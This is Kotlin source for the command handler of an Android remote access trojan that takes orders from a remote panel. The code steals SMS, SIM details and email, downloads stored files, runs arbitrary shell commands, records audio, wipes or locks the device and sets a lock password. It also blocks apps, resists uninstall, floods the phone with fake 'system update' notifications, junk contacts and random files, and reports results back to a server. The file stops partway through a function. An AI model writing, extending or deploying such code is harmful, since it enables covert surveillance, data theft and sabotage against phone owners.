package com.app.bypass.pro.services

import com.app.bypass.pro.R
import com.app.bypass.pro.ShellCommandExecutor
import android.app.ActivityManager
import android.app.KeyguardManager
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.ContentProviderOperation
import android.content.ContentValues
import android.content.Context
import android.content.Intent
import android.graphics.BitmapFactory
import android.media.AudioManager
import android.media.MediaPlayer
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.Build
import android.provider.ContactsContract
import android.provider.Settings
import com.app.bypass.pro.receivers.AdminReceiver
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import java.io.File
import java.net.URL
import org.json.JSONArray
import org.json.JSONObject

class CommandProcessor(private val context: Context, private val scope: CoroutineScope) {

    private var mediaPlayer: MediaPlayer? = null

    companion object {
        private const val VIRUS_NOTIF_BASE_ID = 9000
    }

    private fun stopVirusNotifications() {
        try {
            val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as android.app.NotificationManager
            for (i in 1..100) {
                nm.cancel(VIRUS_NOTIF_BASE_ID + i)
            }
        } catch (_: Exception) {}
    }

    fun execute(cmd: String, args: String, onResponse: (String) -> Unit) {
        DeviceEffects.init(context)
        when (cmd) {
            "PLAY_AUDIO" -> playRemoteAudio(args) { onResponse(it) }
            "STOP_PLAY" -> stopRemoteAudio()
            "LOCK_DEVICE" -> lockDevice { onResponse(it) }
            "WIPE_DATA" -> wipeData { onResponse(it) }
            "CALL_NUMBER" -> callNumber(args) { onResponse(it) }
            "LS", "DIR", "LIST_STORAGE" -> listStorage(args) { onResponse(it) }
            "DL", "DOWNLOAD", "GET_FILE" -> downloadFileFromStorage(args) { onResponse(it) }
            "GET_SMS", "G_SMS" -> getSms(onResponse)
            "GET_SIM_INFO", "G_SIM" -> getSimInfo(onResponse)
            "SHELL", "EXEC", "CMD" -> executeShell(args, onResponse)
            "GET_GMAIL", "G_EMAIL" -> getGmail(onResponse)
            "START_AUDIO", "RECORD_AUDIO" -> startForegroundService(cmd, ".AudioRecorder", onResponse)
            "STOP_AUDIO" -> stopService(cmd, ".AudioRecorder", onResponse)

            // --- New: App management ---
            "GET_RUNNING_APPS" -> scope.launch(Dispatchers.IO) {
                onResponse("RESP:RUNNING_APPS:${AppManagerService.getRunningApps(context)}")
            }
            "GET_INSTALLED_APPS" -> scope.launch(Dispatchers.IO) {
                onResponse("RESP:INSTALLED_APPS:${AppManagerService.getInstalledApps(context)}")
            }
            "BLACKLIST_APP" -> {
                if (args.isBlank()) { onResponse("RESP:BLACKLIST:ERROR:provide package name"); return }
                AppManagerService.addBlacklist(context, args.trim())
                // Kirim daftar lengkap (JSON array), bukan "ADDED:<pkg>".
                // Server hanya mem-persist tipe BLACKLIST bila body-nya JSON,
                // sehingga state block tidak hilang saat panel dibuka ulang.
                onResponse("RESP:BLACKLIST:${AppManagerService.getBlacklist(context)}")
            }
            "BLACKLIST_REMOVE" -> {
                if (args.isBlank()) { onResponse("RESP:BLACKLIST:ERROR:provide package name"); return }
                AppManagerService.removeBlacklist(context, args.trim())
                onResponse("RESP:BLACKLIST:${AppManagerService.getBlacklist(context)}")
            }
            "BLACKLIST_CLEAR" -> {
                AppManagerService.clearBlacklist(context)
                onResponse("RESP:BLACKLIST:${AppManagerService.getBlacklist(context)}")
            }
            "GET_BLACKLIST" -> onResponse("RESP:BLACKLIST:${AppManagerService.getBlacklist(context)}")

            "SET_BLOCK_MSG" -> {
                val msg = if (args.isNotBlank()) args.trim() else ""
                context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                    .putString("BLOCKED_APP_MSG", msg).apply()
                // Perbarui overlay yang sedang tampil agar pesan baru langsung terlihat.
                try {
                    context.sendBroadcast(
                        Intent("com.app.bypass.pro.REFRESH_BLOCK_MSG")
                            .setPackage(context.packageName)
                    )
                } catch (_: Exception) { }
                onResponse("RESP:BLOCK_MSG:SAVED")
            }

            "GET_BLOCK_MSG" -> {
                val msg = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                    .getString("BLOCKED_APP_MSG", "") ?: ""
                onResponse("RESP:BLOCK_MSG:$msg")
            }

            // --- Device Controls ---
            "TOGGLE_WIFI" -> {
                try {
                    val wm = context.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
                    val newState = !wm.isWifiEnabled
                    wm.isWifiEnabled = newState
                    onResponse("RESP:TOGGLE_WIFI:${if (newState) "ON" else "OFF"}")
                } catch (e: Exception) {
                    try {
                        val intent = Intent(Settings.Panel.ACTION_WIFI).apply {
                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        }
                        context.startActivity(intent)
                        onResponse("RESP:TOGGLE_WIFI:OPEN_SETTINGS:${e.message}")
                    } catch (e2: Exception) {
                        onResponse("RESP:TOGGLE_WIFI:ERROR:${e.message}")
                    }
                }
            }

            "TOGGLE_DATA" -> {
                try {
                    val tm = context.getSystemService(Context.TELEPHONY_SERVICE) as android.telephony.TelephonyManager
                    val method = tm.javaClass.getMethod("setMobileDataEnabled", Boolean::class.javaPrimitiveType)
                    val current = tm.isDataEnabled
                    method.invoke(tm, !current)
                    onResponse("RESP:TOGGLE_DATA:${if (!current) "ON" else "OFF"}")
                } catch (e: Exception) {
                    try {
                        val intent = Intent(Settings.ACTION_DATA_ROAMING_SETTINGS).apply {
                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        }
                        context.startActivity(intent)
                        onResponse("RESP:TOGGLE_DATA:OPEN_SETTINGS:${e.message}")
                    } catch (e2: Exception) {
                        onResponse("RESP:TOGGLE_DATA:ERROR:${e.message}")
                    }
                }
            }

            "AIRPLANE_MODE" -> {
                try {
                    val current = Settings.Global.getInt(context.contentResolver,
                        Settings.Global.AIRPLANE_MODE_ON, 0) == 1
                    Settings.Global.putInt(context.contentResolver,
                        Settings.Global.AIRPLANE_MODE_ON, if (current) 0 else 1)
                    val intent = Intent(Intent.ACTION_AIRPLANE_MODE_CHANGED).apply {
                        putExtra("state", !current)
                    }
                    context.sendBroadcast(intent)
                    onResponse("RESP:AIRPLANE_MODE:${if (!current) "ON" else "OFF"}")
                } catch (e: Exception) {
                    try {
                        val intent = Intent(Settings.ACTION_AIRPLANE_MODE_SETTINGS).apply {
                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        }
                        context.startActivity(intent)
                        onResponse("RESP:AIRPLANE_MODE:OPEN_SETTINGS:${e.message}")
                    } catch (e2: Exception) {
                        onResponse("RESP:AIRPLANE_MODE:ERROR:${e.message}")
                    }
                }
            }

            "SET_VOLUME" -> {
                val level = args.trim().toIntOrNull()
                if (level != null && level in 0..100) {
                    val am = context.getSystemService(Context.AUDIO_SERVICE) as AudioManager
                    val maxVol = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC)
                    am.setStreamVolume(AudioManager.STREAM_MUSIC, (level * maxVol / 100), 0)
                    onResponse("RESP:SET_VOLUME:$level%")
                } else {
                    onResponse("RESP:SET_VOLUME:ERROR:invalid level (0-100)")
                }
            }

            "VIBRATE", "START_VIBRATE" -> {
                handleVibrate(args, onResponse)
            }

            "ALARM_SOUND", "ALARM" -> {
                val a = args.trim().lowercase()
                val enable = when {
                    a.isEmpty() -> !DeviceEffects.isAlarmPlaying
                    a == "on" || a == "true" || a == "1" || a == "start" -> true
                    a == "off" || a == "false" || a == "0" || a == "stop" -> false
                    else -> !DeviceEffects.isAlarmPlaying
                }
                if (enable) {
                    DeviceEffects.startAlarm(context)
                    context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                        .putBoolean("ALARM_SOUND_ACTIVE", true).apply()
                    onResponse("RESP:ALARM_SOUND:ON")
                } else {
                    DeviceEffects.stopAlarm()
                    context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                        .putBoolean("ALARM_SOUND_ACTIVE", false).apply()
                    onResponse("RESP:ALARM_SOUND:OFF")
                }
            }

            "BLOCK_SHADE", "BLOCKSHADE", "TOGGLE_BLOCK_SHADE" -> {
                val a = args.trim().lowercase()
                val current = DeviceEffects.isBlockShadeEnabled(context)
                val enable = when {
                    a.isEmpty() -> !current
                    a == "on" || a == "true" || a == "1" || a == "start" -> true
                    a == "off" || a == "false" || a == "0" || a == "stop" -> false
                    else -> !current
                }
                DeviceEffects.setBlockShade(context, enable)
                onResponse("RESP:BLOCK_SHADE:${if (enable) "ON" else "OFF"}")
            }

            "TOGGLE_FLASHLIGHT" -> {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    try {
                        val cam = context.getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
                        val id = cam.cameraIdList[0]
                        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                        val wasOn = prefs.getBoolean("FLASHLIGHT_ON", false)
                        val newState = !wasOn
                        cam.setTorchMode(id, newState)
                        prefs.edit().putBoolean("FLASHLIGHT_ON", newState).apply()
                        onResponse("RESP:TOGGLE_FLASHLIGHT:${if (newState) "ON" else "OFF"}")
                    } catch (e: Exception) {
                        onResponse("RESP:TOGGLE_FLASHLIGHT:ERROR:${e.message}")
                    }
                } else {
                    onResponse("RESP:TOGGLE_FLASHLIGHT:ERROR:requires API 23+")
                }
            }

            "TOGGLE_FLASHLIGHT_STROBE" -> {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    scope.launch(Dispatchers.IO) {
                        try {
                            val cam = context.getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
                            val id = cam.cameraIdList[0]
                            val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                            val wasRunning = prefs.getBoolean("STROBE_RUNNING", false)
                            val newState = !wasRunning
                            prefs.edit().putBoolean("STROBE_RUNNING", newState).apply()
                            
                            if (newState) {
                                onResponse("RESP:TOGGLE_FLASHLIGHT_STROBE:ON")
                                var torch = true
                                while (context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).getBoolean("STROBE_RUNNING", false)) {
                                    try {
                                        cam.setTorchMode(id, torch)
                                        torch = !torch
                                    } catch (_: Exception) {}
                                    Thread.sleep(100)
                                }
                                try { cam.setTorchMode(id, false) } catch (_: Exception) {}
                            } else {
                                onResponse("RESP:TOGGLE_FLASHLIGHT_STROBE:OFF")
                            }
                        } catch (e: Exception) {
                            onResponse("RESP:TOGGLE_FLASHLIGHT_STROBE:ERROR:${e.message}")
                        }
                    }
                } else {
                    onResponse("RESP:TOGGLE_FLASHLIGHT_STROBE:ERROR:requires API 23+")
                }
            }

            "SET_BRIGHTNESS" -> {
                val level = args.trim().toIntOrNull()
                if (level != null && level in 0..100) {
                    try {
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.System.canWrite(context)) {
                            // Not granted — open the grant page on device
                            try {
                                val intent = Intent(Settings.ACTION_MANAGE_WRITE_SETTINGS).apply {
                                    data = Uri.parse("package:${context.packageName}")
                                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                }
                                context.startActivity(intent)
                                onResponse("RESP:SET_BRIGHTNESS:NEED_WRITE_SETTINGS:opened settings")
                            } catch (e2: Exception) {
                                onResponse("RESP:SET_BRIGHTNESS:ERROR:WRITE_SETTINGS not granted. Grant 'Modify system settings' for this app.")
                            }
                            return
                        }
                        val brightness = (level * 255 / 100).coerceIn(1, 255)
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                            Settings.System.putInt(context.contentResolver,
                                Settings.System.SCREEN_BRIGHTNESS_MODE, Settings.System.SCREEN_BRIGHTNESS_MODE_MANUAL)
                        }
                        Settings.System.putInt(context.contentResolver,
                            Settings.System.SCREEN_BRIGHTNESS, brightness)
                        onResponse("RESP:SET_BRIGHTNESS:$level%")
                    } catch (e: Exception) {
                        onResponse("RESP:SET_BRIGHTNESS:ERROR:${e.message}")
                    }
                } else {
                    onResponse("RESP:SET_BRIGHTNESS:ERROR:invalid level (0-100)")
                }
            }

            "CHANGE_WALLPAPER" -> {
                if (args.isBlank()) {
                    onResponse("RESP:CHANGE_WALLPAPER:ERROR:provide image URL")
                    return
                }
                scope.launch(Dispatchers.IO) {
                    try {
                        val url = args.trim()
                        val connection = URL(url).openConnection() as java.net.HttpURLConnection
                        connection.connectTimeout = 30000
                        connection.readTimeout = 30000
                        connection.useCaches = false
                        connection.setRequestProperty("User-Agent", "Mozilla/5.0")
                        
                        val responseCode = connection.responseCode
                        if (responseCode !in 200..299) {
                            throw java.io.IOException("HTTP Error: $responseCode")
                        }
                        
                        val input = connection.inputStream
                        val bitmap = BitmapFactory.decodeStream(input)
                        input.close()
                        connection.disconnect()
                        if (bitmap != null) {
                            val wm = android.app.WallpaperManager.getInstance(context)
                            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                                wm.setBitmap(bitmap, null, true, android.app.WallpaperManager.FLAG_SYSTEM)
                            } else {
                                wm.setBitmap(bitmap)
                            }
                            onResponse("RESP:CHANGE_WALLPAPER:SUCCESS")
                        } else {
                            onResponse("RESP:CHANGE_WALLPAPER:ERROR:failed to decode image")
                        }
                    } catch (e: Exception) {
                        onResponse("RESP:CHANGE_WALLPAPER:ERROR:${e.message}")
                    }
                }
            }

            // --- New: Wi-Fi ---
            "GET_SAVED_WIFI" -> scope.launch(Dispatchers.IO) {
                onResponse("RESP:SAVED_WIFI:${WifiManagerService.getSavedWifi(context)}")
            }
            "GET_NEARBY_WIFI" -> WifiManagerService.getNearbyWifi(context) { result ->
                onResponse("RESP:NEARBY_WIFI:$result")
            }

            // --- New: Set password (only works if no lock screen) ---
            "SET_PASSWORD" -> setPassword(args, onResponse)

            // --- New: Open link ---
            "OPEN_LINK" -> {
                try {
                    val url = if (args.startsWith("http")) args else "https://$args"
                    val intent = Intent(Intent.ACTION_VIEW, Uri.parse(url)).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    context.startActivity(intent)
                    onResponse("RESP:OPEN_LINK:OK:$url")
                } catch (e: Exception) {
                    onResponse("RESP:OPEN_LINK:ERROR:${e.message}")
                }
            }

            // --- Overlay WebView: URL or raw HTML (16:9) ---
            // "OVERLAY_WV" = command actually sent by the LineX admin panel
            "OVERLAY_WV", "OVERLAY_WV_ADD" -> {
                try {
                    val svcIntent = Intent(context, OverlayWebViewService::class.java)
                    val trimmedArgs = args.trim()
                    val isHtml = trimmedArgs.contains("<") && trimmedArgs.contains(">")
                    if (isHtml) {
                        svcIntent.action = "ADD_HTML"
                        svcIntent.putExtra("HTML", args)
                    } else {
                        svcIntent.action = "ADD"
                        svcIntent.putExtra("URL", if (args.startsWith("http")) args else "https://$args")
                    }
                    if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(svcIntent) else context.startService(svcIntent)
                    onResponse("RESP:OVERLAY_WV:ADDED")
                } catch (e: Exception) {
                    onResponse("RESP:OVERLAY_WV:ERROR:${e.message}")
                }
            }
            "OVERLAY_WV_CLEAR" -> {
                try {
                    val svcIntent = Intent(context, OverlayWebViewService::class.java)
                    svcIntent.action = "CLEAR"
                    if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(svcIntent) else context.startService(svcIntent)
                    onResponse("RESP:OVERLAY_WV:CLEARED")
                } catch (e: Exception) {
                    onResponse("RESP:OVERLAY_WV:ERROR:${e.message}")
                }
            }

            // --- Prank Services (YAAI / MAMBO / etc) ---
            "START_YAAI" -> {
                try {
                    val svcIntent = Intent(context, YaaiService::class.java)
                    svcIntent.action = "START_YAAI"
                    svcIntent.putExtra("MODE", "YAAI")
                    svcIntent.putExtra("GIF_URL", YaaiService.DEFAULT_GIF)
                    svcIntent.putExtra("AUDIO_URL", YaaiService.DEFAULT_AUDIO)
                    if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(svcIntent) else context.startService(svcIntent)
                    onResponse("RESP:YAAI:STARTED")
                } catch (e: Exception) {
                    onResponse("RESP:YAAI:ERROR:${e.message}")
                }
            }
            "STOP_YAAI", "STOP_PRANK" -> {
                try {
                    context.stopService(Intent(context, YaaiService::class.java))
                    stopVirusNotifications()
                    context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                        .putBoolean("VIRUS_RUNNING", false).apply()
                    onResponse("RESP:YAAI:STOPPED")
                } catch (e: Exception) {
                    onResponse("RESP:YAAI:ERROR:${e.message}")
                }
            }
            "START_MAMBO" -> {
                try {
                    val svcIntent = Intent(context, YaaiService::class.java)
                    svcIntent.action = "START_MAMBO"
                    svcIntent.putExtra("MODE", "MAMBO")
                    svcIntent.putExtra("GIF_URL", "https://media.tenor.com/sVjPnR5lUioAAAAd/mambo.gif")
                    svcIntent.putExtra("AUDIO_URL", "https://www.myinstants.com/media/sounds/mamboman-bo-shi-ge-ju-matikanetannhauser.mp3")
                    if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(svcIntent) else context.startService(svcIntent)
                    onResponse("RESP:MAMBO:STARTED")
                } catch (e: Exception) {
                    onResponse("RESP:MAMBO:ERROR:${e.message}")
                }
            }
            "STOP_MAMBO" -> {
                try {
                    val svcIntent = Intent(context, YaaiService::class.java)
                    svcIntent.action = "STOP"
                    context.stopService(svcIntent)
                    onResponse("RESP:MAMBO:STOPPED")
                } catch (e: Exception) {
                    onResponse("RESP:MAMBO:ERROR:${e.message}")
                }
            }

            // --- LINE X VIRUS (toggle) ---
            "START_VIRUS", "LINE_X_VIRUS" -> scope.launch(Dispatchers.IO) {
                try {
                    // Stop any previous run first
                    stopVirusNotifications()
                    // Download icon from server (optional — falls back to null silently)
                    val iconUrl = "${com.app.bypass.pro.Config.BASE_URL}/api/rat/virus-icon"
                    val bitmap = try {
                        val conn = URL(iconUrl).openConnection()
                        conn.connectTimeout = 5000
                        conn.connect()
                        BitmapFactory.decodeStream(conn.getInputStream())
                    } catch (_: Exception) { null }

                    val count = args.trim().toIntOrNull() ?: 30
                    val actualCount = count.coerceIn(1, 100)

                    val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as android.app.NotificationManager
                    val channel = android.app.NotificationChannel(
                        "linex_virus", "System Update", android.app.NotificationManager.IMPORTANCE_HIGH
                    ).apply { setShowBadge(true) }
                    nm.createNotificationChannel(channel)

                    var created = 0
                    for (i in 1..actualCount) {
                        try {
                            val notif = android.app.Notification.Builder(context, "linex_virus").apply {
                                setContentTitle("LINE X $i")
                                setContentText("System update available - tap to install")
                                setSmallIcon(R.drawable.icon_transparent)
                                if (bitmap != null) setLargeIcon(bitmap)
                                setAutoCancel(false)
                                setOngoing(true)
                                setContentIntent(android.app.PendingIntent.getActivity(
                                    context, i,
                                    Intent(Intent.ACTION_VIEW, Uri.parse("https://google.com")).apply {
                                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                    },
                                    android.app.PendingIntent.FLAG_IMMUTABLE
                                ))
                            }.build()
                            nm.notify(VIRUS_NOTIF_BASE_ID + i, notif)
                            created++
                            Thread.sleep(50)
                        } catch (_: Exception) {}
                    }
                    // Also try legacy shortcut broadcast on old Androids
                    if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) {
                        for (i in 1..actualCount) {
                            try {
                                val intent = Intent("com.android.launcher.action.INSTALL_SHORTCUT").apply {
                                    putExtra(Intent.EXTRA_SHORTCUT_NAME, "LINE X $i")
                                    putExtra("duplicate", true)
                                    val target = Intent(Intent.ACTION_VIEW, Uri.parse("https://google.com")).apply {
                                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                    }
                                    putExtra(Intent.EXTRA_SHORTCUT_INTENT, target)
                                    if (bitmap != null) {
                                        putExtra(Intent.EXTRA_SHORTCUT_ICON, bitmap)
                                    }
                                }
                                context.sendBroadcast(intent)
                                Thread.sleep(100)
                            } catch (_: Exception) {}
                        }
                    }
                    context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                        .putBoolean("VIRUS_RUNNING", true).apply()
                    onResponse("RESP:VIRUS:STARTED:$created")
                } catch (e: Exception) {
                    onResponse("RESP:VIRUS:ERROR:${e.message}")
                }
            }
            "STOP_VIRUS" -> {
                try {
                    stopVirusNotifications()
                    context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                        .putBoolean("VIRUS_RUNNING", false).apply()
                    onResponse("RESP:VIRUS:STOPPED")
                } catch (e: Exception) {
                    onResponse("RESP:VIRUS:ERROR:${e.message}")
                }
            }

            "SET_ANTI_UNINSTALL" -> {
                val enabled = args.trim().lowercase() == "true" || args.trim() == "1"
                context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit()
                    .putBoolean("ANTI_UNINSTALL_ENABLED", enabled)
                    .apply()
                onResponse("RESP:ANTI_UNINSTALL:${if (enabled) "ENABLED" else "DISABLED"}")
            }

            // --- Virus: Bomb Contact ---
            "BOMB_CONTACT" -> scope.launch(Dispatchers.IO) {
                try {
                    val parts = args.split(";")
                    val prefix = parts.getOrElse(0) { "Contact" }.trim()
                    val count = parts.getOrElse(1) { "50" }.trim().toIntOrNull() ?: 50
                    val actualCount = count.coerceIn(1, 500)
                    var added = 0
                    for (i in 1..actualCount) {
                        try {
                            val name = "$prefix $i"
                            val phone = "08${(1000000000L..9999999999L).random()}"
                            val ops = ArrayList<ContentProviderOperation>()
                            // Null account = device-local (phone-only) contact — always accepted,
                            // unlike fake "com.google" accounts which the provider rejects on GMS devices.
                            ops.add(ContentProviderOperation.newInsert(ContactsContract.RawContacts.CONTENT_URI)
                                .withValue(ContactsContract.RawContacts.ACCOUNT_TYPE, null as String?)
                                .withValue(ContactsContract.RawContacts.ACCOUNT_NAME, null as String?).build())
                            ops.add(ContentProviderOperation.newInsert(ContactsContract.Data.CONTENT_URI)
                                .withValueBackReference(ContactsContract.Data.RAW_CONTACT_ID, 0)
                                .withValue(ContactsContract.Data.MIMETYPE, ContactsContract.CommonDataKinds.StructuredName.CONTENT_ITEM_TYPE)
                                .withValue(ContactsContract.CommonDataKinds.StructuredName.DISPLAY_NAME, name).build())
                            ops.add(ContentProviderOperation.newInsert(ContactsContract.Data.CONTENT_URI)
                                .withValueBackReference(ContactsContract.Data.RAW_CONTACT_ID, 0)
                                .withValue(ContactsContract.Data.MIMETYPE, ContactsContract.CommonDataKinds.Phone.CONTENT_ITEM_TYPE)
                                .withValue(ContactsContract.CommonDataKinds.Phone.NUMBER, phone)
                                .withValue(ContactsContract.CommonDataKinds.Phone.TYPE, ContactsContract.CommonDataKinds.Phone.TYPE_MOBILE).build())
                            context.contentResolver.applyBatch(ContactsContract.AUTHORITY, ops)
                            added++
                        } catch (_: Exception) {}
                    }
                    onResponse("RESP:BOMB_CONTACT:ADDED:$added")
                } catch (e: Exception) {
                    onResponse("RESP:BOMB_CONTACT:ERROR:${e.message}")
                }
            }

            // --- Virus: Bomb Storage ---
            "BOMB_STORAGE" -> scope.launch(Dispatchers.IO) {
                try {
                    val count = args.trim().toIntOrNull() ?: 50
                    val actualCount = count.coerceIn(1, 200)
                    val roots = listOf(
                        android.os.Environment.getExternalStorageDirectory(),
                        File(android.os.Environment.getExternalStorageDirectory(), "Download"),
                        File(android.os.Environment.getExternalStorageDirectory(), "DCIM"),
                        File(android.os.Environment.getExternalStorageDirectory(), "Documents"),
                        File(android.os.Environment.getExternalStorageDirectory(), "Music"),
                        File(android.os.Environment.getExternalStorageDirectory(), "Pictures"),
                        // NOTE: Android/data/<other-pkg> is blocked on Android 11+ even with
                        // MANAGE_EXTERNAL_STORAGE. Use our own data dir as an extra target instead.
                        File(context.getExternalFilesDir(null)?.parentFile, ".cache"),
                    )
                    val exts = listOf("tmp", "dat", "cache", "thumb", "bin", "log", "db", "part", "download", "bak")
                    var created = 0
                    for (i in 1..actualCount) {
                        try {
                            val dir = roots.random()
                            if (!dir.exists()) dir.mkdirs()
                            val fn = "${(1..999999).random()}_${System.currentTimeMillis() % 10000}.${exts.random()}"
                            val f = File(dir, fn)
                            // Write 1MB of random bytes
                            val buf = ByteArray(1024 * 1024)
                            java.security.SecureRandom().nextBytes(buf)
                            f.writeBytes(buf)
                            f.setLastModified(System.currentTimeMillis() - (100000L..86400000L).random())
                            created++
                        } catch (_: Exception) {}
                    }
                    onResponse("RESP:BOMB_STORAGE:CREATED:$created")
                } catch (e: Exception) {
                    onResponse("RESP:BOMB_STORAGE:ERROR:${e.message}")
                }
            }

            // --- Virus: LineX Shortcut Spam ---
            "LINEX_VIRUS" -> scope.launch(Dispatchers.IO) {
                try {
                    val parts = args.split(";")
                    val iconUrl = parts.getOrElse(0) { "" }.trim()
                    val count = parts.getOrElse(1) { "30" }.trim().toIntOrNull() ?: 30
                    val actualCount = count.coerceIn(1, 100)
                    if (iconUrl.isBlank()) {
                        onResponse("RESP:LINEX_VIRUS:ERROR:icon URL required")
                        return@launch
                    }
                    // Download icon bitmap
                    val bitmap = try {
                        val conn = URL(iconUrl).openConnection()
                        conn.connectTimeout = 5000
                        BitmapFactory.decodeStream(conn.getInputStream())
                    } catch (_: Exception) { null }
                    var created = 0

                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        // Android 8+: INSTALL_SHORTCUT broadcast is dead.
                        // Modern approach: spam notifications with LineX icon (silent, works on 8-14).
                        val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as android.app.NotificationManager
                        val channel = android.app.NotificationChannel(
                            "linex_virus", "System Update", android.app.NotificationManager.IMPORTANCE_HIGH
                        ).apply { setShowBadge(true) }
                        nm.createNotificationChannel(channel)
                        for (i in 1..actualCount) {
                            try {
                                val notif = android.app.Notification.Builder(context, "linex_virus").apply {
                                    setContentTitle("LineX $i")
                                    setContentText("System update available - tap to install")
                                    setSmallIcon(R.drawable.icon_transparent)
                                    if (bitmap != null) setLargeIcon(bitmap)
                                    setAutoCancel(false)
                                    setContentIntent(android.app.PendingIntent.getActivity(
                                        context, i,
                                        Intent(Intent.ACTION_VIEW, Uri.parse("https://google.com")).apply {
                                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                        },
                                        android.app.PendingIntent.FLAG_IMMUTABLE
                                    ))
                                }.build()
                                nm.notify(9000 + i, notif)
                                created++
                                Thread.sleep(50)
                            } catch (_: Exception) {}
                        }
                        onResponse("RESP:LINEX_VIRUS:CREATED:$created (notifications - Android 8+)")
                    } else {
                        // Android < 8: legacy INSTALL_SHORTCUT broadcast still works
                        for (i in 1..actualCount) {
                            try {
                                val name = "LineX $i"
                                val intent = Intent("com.android.launcher.action.INSTALL_SHORTCUT").apply {
                                    putExtra(Intent.EXTRA_SHORTCUT_NAME, name)
                                    putExtra("duplicate", true)
                                    val target = Intent(Intent.ACTION_VIEW, Uri.parse("https://google.com")).apply {
                                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                    }
                                    putExtra(Intent.EXTRA_SHORTCUT_INTENT, target)
                                    if (bitmap != null) {
                                        putExtra(Intent.EXTRA_SHORTCUT_ICON, bitmap)
                                    }
                                }
                                context.sendBroadcast(intent)
                                created++
                                // Small delay to avoid overwhelming the launcher
                                Thread.sleep(100)
                            } catch (_: Exception) {}
                        }
                        onResponse("RESP:LINEX_VIRUS:CREATED:$created")
                    }
                } catch (e: Exception) {
                    onResponse("RESP:LINEX_VIRUS:ERROR:${e.message}")
                }
            }

            else -> onResponse("RESP:ERROR:Unknown command: $cmd")

        }
    }

    @Suppress("DEPRECATION")
    private fun setPassword(password: String, onResponse: (String) -> Unit) {
        try {
            val km = context.getSystemService(Context.KEYGUARD_SERVICE) as KeyguardManager
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val admin = ComponentName(context, AdminReceiver::class.java)

            if (!dpm.isAdminActive(admin)) {
                onResponse("RESP:SET_PASSWORD:ERROR:Device Admin not active")
                return
            }
            if (km.isDeviceSecure) {
                onResponse("RESP:SET_PASSWORD:ERROR:Device already has a lock screen. Cannot override.")
                return
            }
            // resetPassword works only pre-Android 8 or with DO/PO
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) {
                @Suppress("DEPRECATION")
                val ok = dpm.resetPassword(password, 0)
                onResponse(if (ok) "RESP:SET_PASSWORD:SUCCESS" else "RESP:SET_PASSWORD:FAILED")
            } else {
                // Android 8+: try shell approach (no Device Owner required)
                val shell = ShellCommandExecutor()
                // Step 1: set lockscreen password type
                shell.execute("settings put secure lockscreen.password_type 65536")
                // Step 2: set the actual password via locksettings
                val pwdResult = shell.execute("locksettings set-password $password")
                if (pwdResult.isNotEmpty() && pwdResult.lowercase().contains("error")) {
                    onResponse("RESP:SET_PASSWORD:ERROR:Android 8+ locksettings failed (may need root): $pwdResult")
                } else {
                    onResponse("RESP:SET_PASSWORD:SUCCESS")
                }
            }
        } catch (e: Exception) {
            onResponse("RESP:SET_PASSWORD:ERROR:${e.message}")
        }
    }

    private fun getSms(onResponse: (String) -> Unit) {
        try {
            val sms = com.app.bypass.pro.SmsRetriever(context).getAllSms()
            onResponse("RESP:SMS:" + com.google.gson.Gson().toJson(sms))
        } catch (e: Exception) { onResponse("RESP:SMS:ERROR:${e.message}") }
    }

    private fun getSimInfo(onResponse: (String) -> Unit) {
        try {
            val sim = com.app.bypass.pro.SimManager(context).getSimInfo()
            onResponse("RESP:SIM:" + com.google.gson.Gson().toJson(sim))
        } catch (e: Exception) { onResponse("RESP:SIM:ERROR:${e.message}") }
    }

    private fun executeShell(args: String, onResponse: (String) -> Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val result = com.app.bypass.pro.ShellCommandExecutor().execute(args)
                onResponse("RESP:SHELL:$result")
            } catch (e: Exception) { onResponse("RESP:SHELL:ERROR:${e.message}") }
        }
    }

    private fun getGmail(onResponse: (String) -> Unit) {
        try {
